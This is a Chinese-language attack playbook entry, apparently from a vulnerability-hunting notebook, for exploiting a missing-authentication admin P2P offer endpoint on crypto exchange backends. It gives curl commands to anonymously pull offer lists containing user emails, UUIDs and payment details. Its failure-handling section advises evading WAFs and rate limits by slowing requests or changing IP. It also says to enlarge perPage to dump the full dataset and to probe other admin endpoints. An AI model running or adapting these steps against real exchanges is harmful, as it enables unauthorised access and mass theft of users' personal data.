# 管理端 P2P 挂单接口匿名越权 + 用户 PII 泄露（swagger 标注 Admin 的接口漏配鉴权）

## 前置条件
- 目标后端为 Mash Server 系交易所（/swagger.json 未授权可读，参见同目标 swagger 条目）；
- swagger.json 中目标接口 tags 含 "Admin"（可用 jq '.paths["/api/p2p/offer"].get.tags' 确认）；
- 无需任何账号 / Cookie / Authorization 头。

## 请求 / 命令
# 1) 匿名直打管理端 P2P 挂单列表
curl -sk -o p2p_offers.json -w '%{http_code} %{size_download}\n' \
  'https://<HOST>/api/p2p/offer?perPage=100'

# 2) 对照组：同标注 Admin 的其它接口应有鉴权（排除"全站无鉴权"误判）
curl -sk -o /dev/null -w '%{http_code}\n' 'https://<HOST>/api/ico/creator/launch/plan'

## 判据
- 步骤 1 返回 HTTP 200 + 数 KB JSON：items[] 含 userId(UUID)、user.email、支付方式、成交配置等全量挂单字段与用户 PII → 越权成立；
- 步骤 2 返回 401 {"message":"Authentication Required: Missing session ID"} → 证明鉴权中间件在位、仅该接口漏配 → 定性为"管理端接口越权暴露"而非全局无鉴权。

## 失败时的常见原因
- 返回 401：目标已修补，或该部署给 /api/p2p/* 加了全局守卫；换 swagger 里其它 Admin/内部 tags 的接口逐个试漏配面；
- 返回 403/429：前置 WAF 或限速，降频（≥2s 间隔）或换出口 IP；
- 返回 200 但 items 为空：平台尚无挂单，接口本身仍可达（200+空数组同样证明无鉴权，可降低严重度评级）。

## 延伸
- perPage 可调大拖全量；用 swagger.json 里同 tags 的其它读写接口继续排查漏配（本目标同类手法已中过一次）。
